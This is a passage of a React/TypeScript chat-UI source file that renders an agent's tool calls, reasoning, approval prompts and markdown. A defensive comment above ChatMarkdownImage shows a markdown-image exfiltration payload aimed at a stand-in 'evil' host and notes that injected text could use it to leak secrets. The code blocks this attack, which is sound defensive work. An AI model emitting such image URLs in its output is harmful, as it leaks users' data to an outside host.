import React, { useEffect, useRef, useState } from "react";
import { usePaneChatPreferences } from "../../lib/usePaneChatPreferences";
import type * as ChatMathModule from "./chatMath";
import { chatMathRehypePlugins, remarkMath } from "./chatMath";
import ReactMarkdown, { defaultUrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";
import type { PluggableList } from "unified";
import {
  ArrowUp,
  BookOpen,
  ChevronDown,
  ChevronRight,
  CircleCheck,
  CircleSlash,
  CircleX,
  Terminal,
  AlertCircle,
  Image as ImageIcon,
  Info,
  Layers,
  Loader2,
  FileText,
} from "lucide-react";
import { cn } from "../../lib/cn";
import { handleExternalLinkClick } from "../../lib/externalLinks";
import { haptic } from "../haptics";
import { CrossfadeSlot } from "../motionPrimitives";
import {
  referenceHistoryDisclosure,
  type ReferenceAbandonedBranch,
  type ReferenceHistoryPage,
  type ReferenceImageRef,
  type ReferencePart,
  type ReferencePayloadRef,
  type ReferenceSkillActivity,
  type ReferenceTaskResult,
} from "./referenceTypes";
import {
  ReferenceStatusBadge,
  ReferenceWorkGroup,
  groupReferenceWorkParts,
  nestedTasksForTool,
  planReferenceWorkNesting,
  referencePartKey,
  referenceWorkActivitySummary,
  referenceWorkGroupCompleted,
  referenceWorkGroupLabel,
  referenceWorkGroupNeedsChrome,
  referenceWorkGroupRunning,
  referenceWorkGroupSharedStatus,
  type ReferenceWorkMember,
  type ReferenceWorkNesting,
} from "./referenceWorkGroup";
import { ChatCodeBlock } from "./messages/ChatCodeBlock";
import { parseFileLinkHref } from "./messages/markdownLinks";
import { chatDensityClasses, useChatDensity } from "./ChatDensityContext";
import { formatDurationCompact, useLiveStopwatch } from "./useLiveStopwatch";
import { DEFAULT_THINKING_DELAY_MS, ThinkingLoader, ThinkingRays } from "./ThinkingLoader";
import { MermaidCodeBlock } from "./messages/mermaidBlock";
import { ZoomableImage } from "./messages/imageLightbox";
import { MarkdownLink } from "./messages/markdownLinks";
import { AGENT_FAILURE_SOURCE, agentFailureLabel } from "./agentFailure";
import { MarkdownTable } from "./messages/markdownTable";
import { ProposedPlanCard } from "./messages/planCard";
import type { ReferencePayloadResult } from "./referencePayload";
import {
  ApprovalMoreOptionsMenu,
  DEFAULT_APPROVAL_EXTRA_OPTIONS,
  type ApprovalExtraOption,
} from "./messages/approvalMoreOptions";
import {
  isPlanPart,
  partExitCode,
  planPartMarkdown,
  tailLines,
} from "./messages/partKinds";

// A lone "~" in agent output is a tilde (a home path, "~5 min"), not a strike: GFM's default would
// strike everything between two of them. Only "~~text~~" strikes.
const CHAT_REMARK_PLUGINS: PluggableList = [[remarkGfm, { singleTilde: false }]];
const CHAT_REMARK_PLUGINS_WITH_MATH: PluggableList = [[remarkGfm, { singleTilde: false }], remarkMath];

export type ActivityState = "thinking" | "running_tool" | "waiting_for_input" | "idle";

export interface ActivityIndicatorProps {
  state: ActivityState;
  label?: string;
  /** Look-delay in ms before visually revealing the shimmer (default 700; 0 shows immediately). */
  delayMs?: number;
  className?: string;
}

export const ActivityIndicator: React.FC<ActivityIndicatorProps> = ({
  state,
  label,
  delayMs = DEFAULT_THINKING_DELAY_MS,
  className,
}) => {
  // One clock for the whole working stretch: thinking -> tool -> thinking keeps counting, and the
  // indicator unmounts (so the clock restarts) only when the turn goes idle.
  const [startedAt] = useState(() => Date.now());
  if (state === "idle") return null;

  const config = {
    thinking: { text: label || "Thinking…", textColor: "text-chat-foreground-secondary", working: true },
    running_tool: { text: label || "Running a tool…", textColor: "text-chat-foreground-secondary", working: true },
    // the agent needs the user: the warning ink, never the "all fine" green
    waiting_for_input: { text: label || "Waiting for you", textColor: "text-status-warning", working: false },
  }[state];

  // thinking, tool and waiting share one slot: a change of state or label crossfades in place,
  // and a working label pulses with the same .work-shimmer-text as a running work row.
  return (
    <div className={cn("inline-flex items-center text-sm", config.textColor, className)}>
      <CrossfadeSlot swapKey={`${state}:${config.text}`}>
        {config.working ? (
          <ThinkingLoader label={config.text} startedAt={startedAt} delayMs={delayMs} />
        ) : (
          <span className="inline-flex items-center gap-2">
            <AlertCircle aria-hidden="true" className="size-3.5 shrink-0" />
            <span className="whitespace-nowrap">{config.text}</span>
          </span>
        )}
      </CrossfadeSlot>
    </div>
  );
};

export interface ChatAttachment {
  id: string;
  name: string;
  type: string;
  url?: string;
  size?: number | string;
  file?: File;
}

export interface AttachmentListProps {
  attachments: ChatAttachment[];
  className?: string;
}

export const AttachmentList: React.FC<AttachmentListProps> = ({
  attachments,
  className,
}) => {
  if (!attachments || attachments.length === 0) return null;

  return (
    <div className={cn("flex flex-wrap gap-2 pt-1.5", className)}>
      {attachments.map((att) => {
        if ((att.type === "image" || att.type.startsWith("image/")) && att.url) {
          return (
            <div
              key={att.id}
              className="relative overflow-hidden rounded-lg border border-chat-border bg-chat-surface max-w-[12.5rem]"
            >
              {/* The thumbnail opens the lightbox: a pasted image is worth a full-screen look. */}
              <ZoomableImage
                src={att.url}
                alt={att.name}
                thumbnailTestId="message-image-thumbnail"
              />
              <div className="pointer-events-none absolute inset-x-0 bottom-0 bg-chat-screen/90 px-1.5 py-0.5 text-xs text-chat-foreground truncate">
                {att.name}
              </div>
            </div>
          );
        }

        return (
          <div
            key={att.id}
            className="flex items-center gap-2 rounded-lg border border-chat-border bg-chat-surface px-2.5 py-1.5 text-xs text-chat-foreground-secondary"
          >
            <FileText aria-hidden="true" className="size-3.5 text-chat-foreground-secondary shrink-0" />
            <span className="truncate max-w-[9rem] font-medium">{att.name}</span>
            {att.size !== undefined && (
              <span className="text-xs text-chat-foreground-secondary font-mono">
                {String(att.size)}
              </span>
            )}
          </div>
        );
      })}
    </div>
  );
};

export type ToolStatus = "running" | "success" | "error";

export interface ToolCallCardProps {
  kind?: "tool";
  toolName: string;
  summary?: string;
  command?: string;
  output?: string;
  status?: "running" | "success" | "error";
  durationMs?: number;
  className?: string;
  workKey?: string;
}

export function getToolVerb(toolName: string): string {
  const lower = (toolName || "").toLowerCase();
  if (["read", "view", "cat", "look_at"].includes(lower)) return "Read";
  if (["edit", "write", "apply_patch", "ast_grep_replace"].includes(lower)) return "Edited";
  if (
    ["grep", "glob", "search", "find", "ast_grep_search"].includes(lower) ||
    lower.startsWith("lsp_")
  )
    return "Searched";
  if (lower.startsWith("web") || lower === "fetch" || lower === "browser") return "Fetched";
  if (lower === "todo") return "Updated todos";
  return `Ran ${toolName || "tool"}`;
}

export interface WorkRowProps {
  label: React.ReactNode;
  canExpand: boolean;
  expanded: boolean;
  onToggle: () => void;
  isError?: boolean;
  isRunning?: boolean;
  className?: string;
  containerTestId?: string;
  expandedContent?: React.ReactNode;
  trailing?: React.ReactNode;
  partKey?: string;
}

/**
 * One line of agent work, drawn the way ovis draws it: a disclosure chevron, the verb in the
 * secondary tone and its target in mono. The body opens by animating the grid track.
 */
export const WorkRow: React.FC<WorkRowProps> = ({
  label,
  canExpand,
  expanded,
  onToggle,
  isError = false,
  isRunning = false,
  className,
  containerTestId,
  expandedContent,
  trailing,
  partKey,
}) => {
  const dc = chatDensityClasses(useChatDensity());
  const rowClass = cn(
    "group flex w-full items-center gap-2 px-0 text-left transition-colors",
    dc.row,
    isError ? "text-chat-danger" : "text-chat-foreground-secondary",
  );
  const rowContent = (
    <>
      <ChevronRight
        aria-hidden="true"
        className={cn(
          "size-3.5 shrink-0 self-start text-chat-foreground-tertiary transition-transform duration-200",
          dc.workChevronOffset,
          expanded && "rotate-90",
          !canExpand && "opacity-40",
        )}
      />
      <div
        className={cn(
          "min-w-0 flex-1 line-clamp-2 break-words",
          dc.workRowText,
          isError ? "text-chat-danger" : isRunning ? "work-shimmer-text" : "text-chat-foreground-secondary",
        )}
      >
        {label}
      </div>
      {trailing}
      {isError && <span className="sr-only">Failed</span>}
      {isRunning && <span className="sr-only">Running</span>}
    </>
  );

  return (
    <div data-testid={containerTestId} data-part-key={partKey} className={cn("w-full", className)}>
      {canExpand ? (
        <button
          type="button"
          aria-expanded={expanded}
          data-testid="work-row"
          onClick={onToggle}
          className={cn(rowClass, "hover:text-chat-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring")}
        >
          {rowContent}
        </button>
      ) : (
        <div data-testid="work-row" className={rowClass}>
          {rowContent}
        </div>
      )}

      {canExpand && (
        <div
          className={cn("chat-accordion-body", !expanded && "pointer-events-none")}
          data-open={expanded ? "true" : "false"}
          aria-hidden={!expanded || undefined}
          {...(!expanded ? { inert: "" as unknown as boolean } : {})}
        >
          <div className="chat-accordion-clip">{expanded ? expandedContent : null}</div>
        </div>
      )}
    </div>
  );
};

/** A running tool's live clock, or a settled call's duration, as a quiet tabular figure. */
const WorkRowDuration: React.FC<{ durationMs?: number; running: boolean }> = ({ durationMs, running }) => {
  const [startedAt] = useState(() => (running ? Date.now() - (durationMs ?? 0) : null));
  const live = useLiveStopwatch(startedAt, running);
  const ms = running ? live : durationMs;
  if (ms == null) return null;
  return (
    <span data-testid="work-row-duration" className="shrink-0 font-mono text-[11.5px] tabular-nums text-chat-foreground-tertiary">
      {formatDurationCompact(ms, running)}
    </span>
  );
};

export const ToolCallCard: React.FC<ToolCallCardProps> = ({
  toolName,
  summary,
  command,
  output,
  status = "success",
  durationMs,
  className,
  workKey: _workKey,
}) => {
  const dc = chatDensityClasses(useChatDensity());
  const isError = status === "error";
  const isRunning = status === "running";
  const [expanded, setExpanded] = useState(isError);
  const wasErrorRef = useRef(isError);
  useEffect(() => {
    if (isError && !wasErrorRef.current) setExpanded(true);
    wasErrorRef.current = isError;
  }, [isError]);
  const canExpand = Boolean(command || output);

  const verb = getToolVerb(toolName);
  const firstLine = command ? command.trim().split("\n")[0] : "";

  const labelNode = summary ? (
    <span>{summary}</span>
  ) : (
    <>
      <span>{verb}</span>
      {firstLine && (
        <>
          {" "}
          <span className="font-mono text-[0.92em] text-chat-foreground-secondary">{firstLine}</span>
        </>
      )}
    </>
  );

  const displayedOutput = output ? (isRunning ? tailLines(output) : output) : "";
  const isCapped = displayedOutput.length > 800 || displayedOutput.split("\n").length > 14;

  const expandedPanel = (
    <div
      className={cn(
        "ml-[1.375rem] mt-1 mb-1.5 max-h-72 space-y-1.5 overflow-y-auto scrollbar-sleek",
        dc.toolCallBody,
        isCapped && "chat-code-capped",
      )}
    >
      {command && (
        <pre
          data-testid="tool-call-input"
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {command}
        </pre>
      )}
      {output && (
        <pre
          data-testid="work-row-output"
          data-live={isRunning || undefined}
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {displayedOutput}
        </pre>
      )}
    </div>
  );

  return (
    <WorkRow
      label={labelNode}
      canExpand={canExpand}
      expanded={expanded}
      onToggle={() => setExpanded((prev) => !prev)}
      isError={isError}
      isRunning={isRunning}
      className={className}
      expandedContent={expandedPanel}
      trailing={durationMs != null || isRunning ? <WorkRowDuration durationMs={durationMs} running={isRunning} /> : undefined}
    />
  );
};

export interface ThinkingBlockProps {
  kind: "thinking";
  text: string;
  source?: "prose";
  workKey?: string;
}

export type ChatWorkItem = ToolCallCardProps | ThinkingBlockProps;

export const ThinkingBlock: React.FC<{
  text: string;
  source?: "prose";
  /** The reasoning is still arriving: rays, a pulsing `Thinking…` and a live clock. */
  streaming?: boolean;
}> = ({
  text,
  source,
  streaming = false,
}) => {
  const [expanded, setExpanded] = useState(false);
  // Only a thought watched live has a length; one loaded from history settles as plain "Thought".
  const [liveSince, setLiveSince] = useState<number | null>(() => (streaming ? Date.now() : null));
  const [thoughtMs, setThoughtMs] = useState<number | null>(null);
  useEffect(() => {
    if (streaming) {
      if (liveSince === null) setLiveSince(Date.now());
      return;
    }
    if (liveSince !== null && thoughtMs === null) setThoughtMs(Date.now() - liveSince);
  }, [liveSince, streaming, thoughtMs]);
  const trimmed = text ? text.trim() : "";
  const firstLine = trimmed ? trimmed.split("\n")[0] : "";
  const canExpand = trimmed.length > 0;
  const isProse = source === "prose";
  const live = streaming && !isProse;
  const phase = live
    ? "Thinking…"
    : thoughtMs === null
      ? "Thought"
      : `Thought for ${formatDurationCompact(thoughtMs, false)}`;

  const labelNode = isProse ? (
    <>
      <span className="sr-only">Message: </span>
      {firstLine && <span>{firstLine}</span>}
    </>
  ) : (
    <>
      {live && <ThinkingRays className="mr-1.5 inline-block align-[-2px]" />}
      <span className="font-medium">{phase}</span>
      {firstLine && (
        <>
          {" "}
          <span className={cn(!live && "text-chat-foreground-tertiary")}>{firstLine}</span>
        </>
      )}
    </>
  );

  const expandedPanel = (
    <div className="remote-panel-reveal ml-[1.375rem] mt-1 mb-1.5 border-l-2 border-chat-border pl-3">
      <p
        tabIndex={0}
        className="font-sans text-sm text-chat-foreground-secondary whitespace-pre-wrap break-words select-text"
      >
        {text}
      </p>
    </div>
  );

  return (
    <WorkRow
      containerTestId="thinking-block"
      label={labelNode}
      canExpand={canExpand}
      expanded={expanded}
      onToggle={() => setExpanded((prev) => !prev)}
      isError={false}
      isRunning={live}
      expandedContent={expandedPanel}
      trailing={live ? <WorkRowDuration running /> : undefined}
    />
  );
};

export interface ApprovalActionCardProps {
  title?: string;
  /** Drawn inside a card that already shows the title: no shell, no header of its own. */
  bare?: boolean;
  description: string;
  confirmLabel?: string;
  declineLabel?: string;
  allowCustomFeedback?: boolean;
  feedbackPlaceholder?: string;
  /** `event`: the button's click, so a caller can tell a tap from a key press */
  onAccept: (feedback?: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  onDecline: (feedback?: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  /** Wider decisions (Cancel, Always allow this session) live behind one menu. */
  extraOptions?: readonly ApprovalExtraOption[];
  /** Without a handler the menu is not drawn: an option nobody can act on is a lie. */
  onChooseOption?: (decision: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  isSubmitting?: boolean;
  className?: string;
}

const APPROVAL_ROW_BASE =
  "flex w-full items-center gap-3 rounded-xl px-2.5 text-left text-chat-foreground transition-colors hover:bg-chat-surface-hover disabled:opacity-50 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring";
const APPROVAL_KEY_CLASS =
  "flex size-6 shrink-0 items-center justify-center rounded-md bg-chat-surface-hover font-mono text-xs text-chat-foreground-secondary";

export const ApprovalActionCard: React.FC<ApprovalActionCardProps> = ({
  title = "Needs your approval",
  bare = false,
  description,
  confirmLabel = "Approve",
  declineLabel = "Decline",
  allowCustomFeedback = true,
  feedbackPlaceholder = "Add instructions or a reason…",
  onAccept,
  onDecline,
  extraOptions,
  onChooseOption,
  isSubmitting = false,
  className,
}) => {
  const density = useChatDensity();
  const dc = chatDensityClasses(density);
  const rowClass = cn(APPROVAL_ROW_BASE, dc.promptOption);
  const [feedback, setFeedback] = useState("");
  const [showFeedbackInput, setShowFeedbackInput] = useState(false);

  const handleConfirm = (event: React.MouseEvent<HTMLButtonElement>) => {
    haptic("success");
    onAccept(feedback.trim() ? feedback.trim() : undefined, event);
  };

  const handleDecline = (event: React.MouseEvent<HTMLButtonElement>) => {
    haptic("warning");
    onDecline(feedback.trim() ? feedback.trim() : undefined, event);
  };

  const actions = (
    <>
      {allowCustomFeedback && showFeedbackInput && (
        <textarea
          value={feedback}
          onChange={(e) => setFeedback(e.target.value)}
          placeholder={feedbackPlaceholder}
          aria-label="Note for the agent"
          rows={2}
          disabled={isSubmitting}
          className={cn(
            "w-full rounded-lg border border-chat-border bg-chat-screen px-3 py-2 text-chat-foreground placeholder:text-chat-foreground-tertiary transition-colors resize-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
            density === "desktop" ? "text-sm" : "text-base",
          )}
        />
      )}

      {/* numbered rows, one per answer, each answerable with its digit; full-width rows keep a
          slip on one from landing on the other */}
      <div className="flex flex-col gap-0.5">
        <button
          type="button"
          data-testid="approval-accept"
          onClick={handleConfirm}
          disabled={isSubmitting}
          aria-busy={isSubmitting || undefined}
          aria-keyshortcuts="1"
          className={rowClass}
        >
          <span aria-hidden="true" className={APPROVAL_KEY_CLASS}>
            {isSubmitting ? <Loader2 className="size-3 animate-spin motion-reduce:animate-none" /> : "1"}
          </span>
          <span className="min-w-0 flex-1 break-words">{confirmLabel}</span>
        </button>
        <button
          type="button"
          data-testid="approval-decline"
          onClick={handleDecline}
          disabled={isSubmitting}
          aria-keyshortcuts="2"
          className={rowClass}
        >
          <span aria-hidden="true" className={APPROVAL_KEY_CLASS}>2</span>
          <span className="min-w-0 flex-1 break-words">{declineLabel}</span>
        </button>
        {allowCustomFeedback && !showFeedbackInput && (
          <button
            type="button"
            onClick={() => setShowFeedbackInput(true)}
            className={cn(
              "flex w-full items-center rounded-xl px-2.5 text-left text-[13px] text-chat-foreground-secondary transition-colors hover:bg-chat-surface-hover hover:text-chat-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
              dc.optionRow,
            )}
          >
            Add a note
          </button>
        )}
        {onChooseOption && (
          <ApprovalMoreOptionsMenu
            options={extraOptions ?? DEFAULT_APPROVAL_EXTRA_OPTIONS}
            disabled={isSubmitting}
            onChoose={(decision, event) => {
              haptic("warning");
              onChooseOption(decision, event);
            }}
          />
        )}
      </div>
    </>
  );

  if (bare) {
    return <div className={cn("space-y-3", className)}>{actions}</div>;
  }

  return (
    <div
      className={cn(
        "my-2.5 space-y-3 rounded-2xl border border-chat-border bg-chat-surface-raised p-3.5 shadow-sm",
        className
      )}
    >
      <div className="space-y-1 min-w-0">
        <h4 className="flex items-start gap-2 text-[15px] font-semibold leading-snug text-chat-danger">
          <AlertCircle aria-hidden="true" className="mt-0.5 size-4 shrink-0 text-chat-danger" />
          <span className="min-w-0 break-words">{title}</span>
        </h4>
        <p className="text-[0.9375rem] text-chat-foreground leading-relaxed break-words">
          {description}
        </p>
      </div>
      {actions}
    </div>
  );
};

/* ------------------------------------------------------------------------- *
 * Herdr reference conversation presentation (plan task 5)
 *
 * Everything below renders the frozen rich shapes of `./referenceTypes.ts` that the
 * task-4 client produces. It is presentation only: it fetches nothing, owns no target,
 * and never invents an assistant turn for a pane whose turns are same-pane output.
 * ------------------------------------------------------------------------- */

/** The tool part of the reference part union, named for a card of its own. */
export type ReferenceToolPart = Extract<ReferencePart, { kind: "tool" }>;
/** The image part of the reference part union. */
export type ReferenceImageRefPart = Extract<ReferencePart, { kind: "image" }>;
/** The background-task part of the reference part union. */
export type ReferenceTaskResultsPart = Extract<ReferencePart, { kind: "taskResult" }>;

/**
 * Where a part's bytes live when the page does not carry them: the owning host serves
 * them, and this component never guesses a URL or a path of its own.
 */
export interface ReferencePartRenderContext {
  /** The owning host's URL for an opaque image ref; `null` renders a labelled chip. */
  resolveImageUrl?: (image: ReferenceImageRef, original?: boolean) => string | null;
  /** Ask for a cut tool output's whole text (the page carries only its head). */
  onRequestWholeOutput?: (outputRef: string) => void;
  /** The output ref a fetch is in flight for, so its button reads as busy. */
  loadingOutputRef?: string | null;
  /**
   * Ask the owning host for a rev3 payload. This component does not fetch.
   * RemoteApp and DesktopChatPane set this on `referenceContext`; the workspace forwards it.
   */
  onLoadPayload?: (payload: ReferencePayloadRef) => void;
  /** The payload ref a load is in flight for, so its button reads as busy. */
  loadingPayloadRef?: string | null;
  /** Loaded rev3 payloads keyed by opaque `payload.ref`, rendered in place of the truncated head. */
  loadedPayloads?: Readonly<Record<string, ReferencePayloadResult>>;
}

/** A turn's own timestamp, as the chat prints it: ISO string, epoch millis, or as given. */
export function formatReferenceTimestamp(timestamp?: string | number | null): string | null {
  if (timestamp === null || timestamp === undefined || timestamp === "") return null;
  if (typeof timestamp === "number") {
    const date = new Date(timestamp);
    return Number.isNaN(date.getTime())
      ? null
      : date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
  }
  const numeric = Number(timestamp);
  const date = Number.isNaN(numeric) ? new Date(timestamp) : new Date(numeric);
  return Number.isNaN(date.getTime())
    ? timestamp
    : date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
}

/**
 * The label for turns a `/tree` walked away from. One abandoned path of four turns and
 * four abandoned paths of one turn are different facts, so `branches` is said out loud.
 */
export function referenceAbandonedSummary(abandoned: ReferenceAbandonedBranch): string {
  const turns = abandoned.count === 1 ? "1 earlier turn" : `${abandoned.count} earlier turns`;
  return abandoned.branches > 1
    ? `${turns} on ${abandoned.branches} branches you navigated away from`
    : `${turns} on a branch you navigated away from`;
}

/** Shown when the transcript carries no summary of the branch that was walked away from. */
export const REFERENCE_ABANDONED_NOTE =
  "The agent kept them in the session file but answers from the branch you chose. Use /tree in the terminal to go back.";

/** What a runtime notice was: a background result by name, anything else by its first line. */
export function referenceNoticeLabel(notice: { text: string; source?: string | null; attempts?: number }): string {
  const source = notice.source;
  if (source === AGENT_FAILURE_SOURCE) return agentFailureLabel(notice.text, notice.attempts);
  if (source === undefined || source === null || source === "" || source === "async-result") {
    return "Background result delivered";
  }
  const first =
    notice.text.split("\n").find((line) => line.trim().length > 0)?.trim() ?? source;
  return first.length > 96 ? `${first.slice(0, 95)}…` : first;
}

/** Evidence of skill activity, said for what it is and not as a claim of completion. */
export function referenceSkillLabel(skill: ReferenceSkillActivity): string {
  if (skill.evidence === "invocation") {
    if (skill.status === "failed") return "Skill invocation failed";
    return skill.status === "requested" ? "Skill requested" : "Skill invoked";
  }
  if (skill.status === "failed") return "Skill read failed";
  return skill.status === "requested" ? "Reading skill requested" : "Skill instructions loaded";
}

/** What the recorded skill evidence does and does not prove. */
export function referenceSkillDetail(skill: ReferenceSkillActivity): string {
  return skill.evidence === "invocation"
    ? "Recorded by the agent's Skill tool. This does not mean the skill's work is complete."
    : "The transcript records loading this skill's instructions. This does not confirm every step was followed.";
}

const REFERENCE_TASK_STATUS_WORDS: Record<ReferenceTaskResult["status"], string> = {
  running: "running",
  completed: "done",
  failed: "failed",
  cancelled: "cancelled",
  unverifiable: "unverifiable",
};

export function referenceTaskStatusWord(status: ReferenceTaskResult["status"]): string {
  return REFERENCE_TASK_STATUS_WORDS[status];
}

/** A background task's elapsed time, as the reference prints it. */
export function formatReferenceDuration(ms: number): string {
  if (ms < 1000) return `${ms}ms`;
  const seconds = ms / 1000;
  if (seconds < 60) return `${Math.round(seconds * 10) / 10}s`;
  const minutes = Math.floor(seconds / 60);
  const rest = Math.round(seconds % 60);
  return rest === 0 ? `${minutes}m` : `${minutes}m ${rest}s`;
}

/** What a finished background task reported about itself, in one line. */
export function referenceTaskResultMeta(task: ReferenceTaskResult): string {
  const meta: string[] = [];
  if (task.agent) meta.push(task.agent);
  if (task.model) meta.push(task.model);
  if (task.durationMs !== undefined && task.durationMs !== null) {
    meta.push(formatReferenceDuration(task.durationMs));
  }
  if (task.turns !== undefined && task.turns !== null) {
    meta.push(`${task.turns} ${task.turns === 1 ? "turn" : "turns"}`);
  }
  if (task.toolCalls !== undefined && task.toolCalls !== null) {
    meta.push(`${task.toolCalls} ${task.toolCalls === 1 ? "tool call" : "tool calls"}`);
  }
  if (task.tokens !== undefined && task.tokens !== null && task.tokens !== 0) {
    meta.push(`${task.tokens} tokens`);
  }
  return meta.join(" · ");
}

/** Where an older page's control sits: idle, in flight, or failed and offering a retry. */
export type ReferenceOlderState = "idle" | "loading" | "failed";

export function referenceOlderControlLabel(state: ReferenceOlderState): string {
  if (state === "loading") return "Loading earlier messages…";
  if (state === "failed") return "Couldn't load earlier messages — retry";
  return "Earlier messages";
}

const REFERENCE_TASK_STATUS_ICONS: Record<
  ReferenceTaskResult["status"],
  React.ComponentType<{ className?: string; "aria-hidden"?: boolean | "true" | "false" }>
> = {
  running: Loader2,
  completed: CircleCheck,
  failed: CircleX,
  cancelled: CircleSlash,
  unverifiable: AlertCircle,
};

/** Only an image the page already holds (data:/blob:) is drawn inline; nothing is fetched for it. */
const INLINE_MARKDOWN_IMAGE = /^(?:data:image\/|blob:)/i;

/**
 * react-markdown strips data:/blob: sources and colon-containing file hrefs (`README.md:42`,
 * `C:\repo\a.ts`, `file:///...`) by default; allow inline images for `src` and valid workspace
 * file links for `href` (which `MarkdownLink` always renders as buttons, never `<a href>`),
 * while leaving every other URL on the library's own safe list.
 */
export function chatMarkdownUrlTransform(url: string, key: string): string {
  if (key === "src" && INLINE_MARKDOWN_IMAGE.test(url)) return url;
  if (key === "href" && parseFileLinkHref(url) !== null) return url;
  return defaultUrlTransform(url);
}

/**
 * Markdown image from agent output. A remote `src` would be fetched the moment it renders, which
 * lets injected text exfiltrate data through the URL (`![](https://evil/?d=secret)`). A remote
 * image is therefore drawn as a link showing its alt text and host that the reader taps to open.
 */
/** Set by markdown `a` overrides: an image inside a link must not render a second, nested anchor. */
export const MarkdownLinkContext = React.createContext(false);

export const ChatMarkdownImage: React.FC<{ src?: string; alt?: string }> = ({ src, alt }) => {
  const insideLink = React.useContext(MarkdownLinkContext);
  if (typeof src === "string" && INLINE_MARKDOWN_IMAGE.test(src)) {
    // The page already carries these bytes, so the thumbnail opens the lightbox.
    if (insideLink) {
      return <img src={src} alt={alt ?? ""} loading="lazy" className="my-1 max-w-full rounded-md" />;
    }
    return <ZoomableImage src={src} alt={alt} thumbnailTestId="markdown-inline-image" />;
  }
  let host = "";
  let href: string | undefined;
  if (typeof src === "string" && src.length > 0) {
    try {
      const url = new URL(src);
      if (url.protocol === "http:" || url.protocol === "https:") {
        host = url.host;
        href = src;
      }
    } catch {
      // not an absolute URL: shown as text only, never fetched or linked
    }
  }
  const label = (alt && alt.trim().length > 0 ? alt.trim() : "Image") + (host ? " (" + host + ")" : "");
  const className =
    "inline-flex items-center gap-1 rounded border border-chat-border bg-chat-surface px-1.5 py-0.5 text-xs text-chat-foreground-secondary";
  const icon = <ImageIcon aria-hidden="true" className="size-3 shrink-0" />;
  return href && !insideLink ? (
    <a
      data-testid="markdown-remote-image"
      href={href}
      target="_blank"
      onClick={handleExternalLinkClick}
      rel="noopener noreferrer"
      className={cn(className, "underline underline-offset-2 hover:text-chat-foreground")}
    >
      {icon}
      <span>{label}</span>
    </a>
  ) : (
    <span data-testid="markdown-remote-image" className={className}>
      {icon}
      <span>{label}</span>
    </span>
  );
};

interface CodeBlockProps {
  inline?: boolean;
  className?: string;
  children?: React.ReactNode;
}

const InlineCode: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  return (
    <code
      className={cn(
        "bg-chat-surface-raised border border-chat-border/40 text-chat-code px-1.5 py-0.5 rounded-md font-mono text-[0.875em]",
        className
      )}
      {...props}
    >
      {children}
    </code>
  );
};

/** The fence language as written, so `c++`, `c#`, `objective-c`, `f#` survive the chip. */
const CODE_FENCE_LANGUAGE_PATTERN = /(?:^|\s)language-([^\s]+)/;

const CodeBlock: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  const match = CODE_FENCE_LANGUAGE_PATTERN.exec(className || "");
  const language = match ? match[1] : "";
  const codeText = String(children).replace(/\n$/, "");
  if (language === "mermaid") {
    // The plain block is the fallback: a diagram that fails, or a reader who asks for the
    // source, still gets the copy and wrap controls every other code block has.
    return (
      <MermaidCodeBlock
        code={codeText}
        fallback={<ChatCodeBlock codeText={codeText} language={language} className={className} {...props} />}
      />
    );
  }
  return <ChatCodeBlock codeText={codeText} language={language} className={className} {...props} />;
};

/**
 * The one chat prose vocabulary, shared by the plain assistant body and rich turns so code
 * blocks (copy, wrap), inline code (0.875em) and blockquotes look the same on both paths. It is
 * hoisted because a map built inside the component hands ReactMarkdown a NEW component identity on every render, which remounts the rendered prose
 * (selection lost, code-block copy state reset) on every poll.
 */
export const CHAT_MARKDOWN_COMPONENTS = {
  code: ({ node, inline, className, children, ...props }: any) => {
    const contentStr = String(children);
    const hasLang = Boolean(className && (className.startsWith("language-") || /language-(\w+)/.test(className)));
    const hasNewline = contentStr.includes("\n");
    const isFenced = hasLang || inline === false || (inline === undefined && hasNewline);
    const isPureInline = !hasLang && !hasNewline && (inline === true || inline === undefined);

    if (isPureInline && !isFenced) {
      return (
        <InlineCode className={className} {...props}>
          {children}
        </InlineCode>
      );
    }
    return (
      <CodeBlock className={className} {...props}>
        {children}
      </CodeBlock>
    );
  },
  pre: ({ children }: any) => <>{children}</>,
  p: ({ children }: any) => {
    const childArray = React.Children.toArray(children);
    const hasBlockChild = childArray.some(
      (child) =>
        React.isValidElement(child) &&
        (child.type === CodeBlock ||
          (typeof child.type === "string" && ["div", "pre", "blockquote", "ul", "ol", "table"].includes(child.type)))
    );
    if (hasBlockChild) {
      return <div className="mb-2.5 last:mb-0">{children}</div>;
    }
    return <p className="mb-2.5 last:mb-0">{children}</p>;
  },
  ul: ({ children }: any) => <ul className="list-disc pl-4 mb-2.5 space-y-1.5">{children}</ul>,
  ol: ({ children }: any) => <ol className="list-decimal pl-4 mb-2.5 space-y-1.5">{children}</ol>,
  h1: ({ children }: any) => (
    <h1 className="mt-4 mb-2 text-xl font-semibold tracking-tight first:mt-0">{children}</h1>
  ),
  h2: ({ children }: any) => (
    <h2 className="mt-3.5 mb-2 text-lg font-semibold tracking-tight first:mt-0">{children}</h2>
  ),
  h3: ({ children }: any) => (
    <h3 className="mt-3 mb-1.5 text-base font-semibold tracking-tight first:mt-0">{children}</h3>
  ),
  h4: ({ children }: any) => (
    <h4 className="mt-1 mb-2 text-sm font-semibold tracking-tight first:mt-0">{children}</h4>
  ),
  h5: ({ children }: any) => (
    <h5 className="mt-1 mb-2 text-sm font-semibold first:mt-0">{children}</h5>
  ),
  h6: ({ children }: any) => (
    <h6 className="mt-1 mb-2 text-xs font-semibold uppercase tracking-wide text-chat-foreground-secondary first:mt-0">
      {children}
    </h6>
  ),
  hr: () => <hr className="my-4 border-0 border-t border-chat-border" />,
  table: ({ children }: any) => <MarkdownTable>{children}</MarkdownTable>,
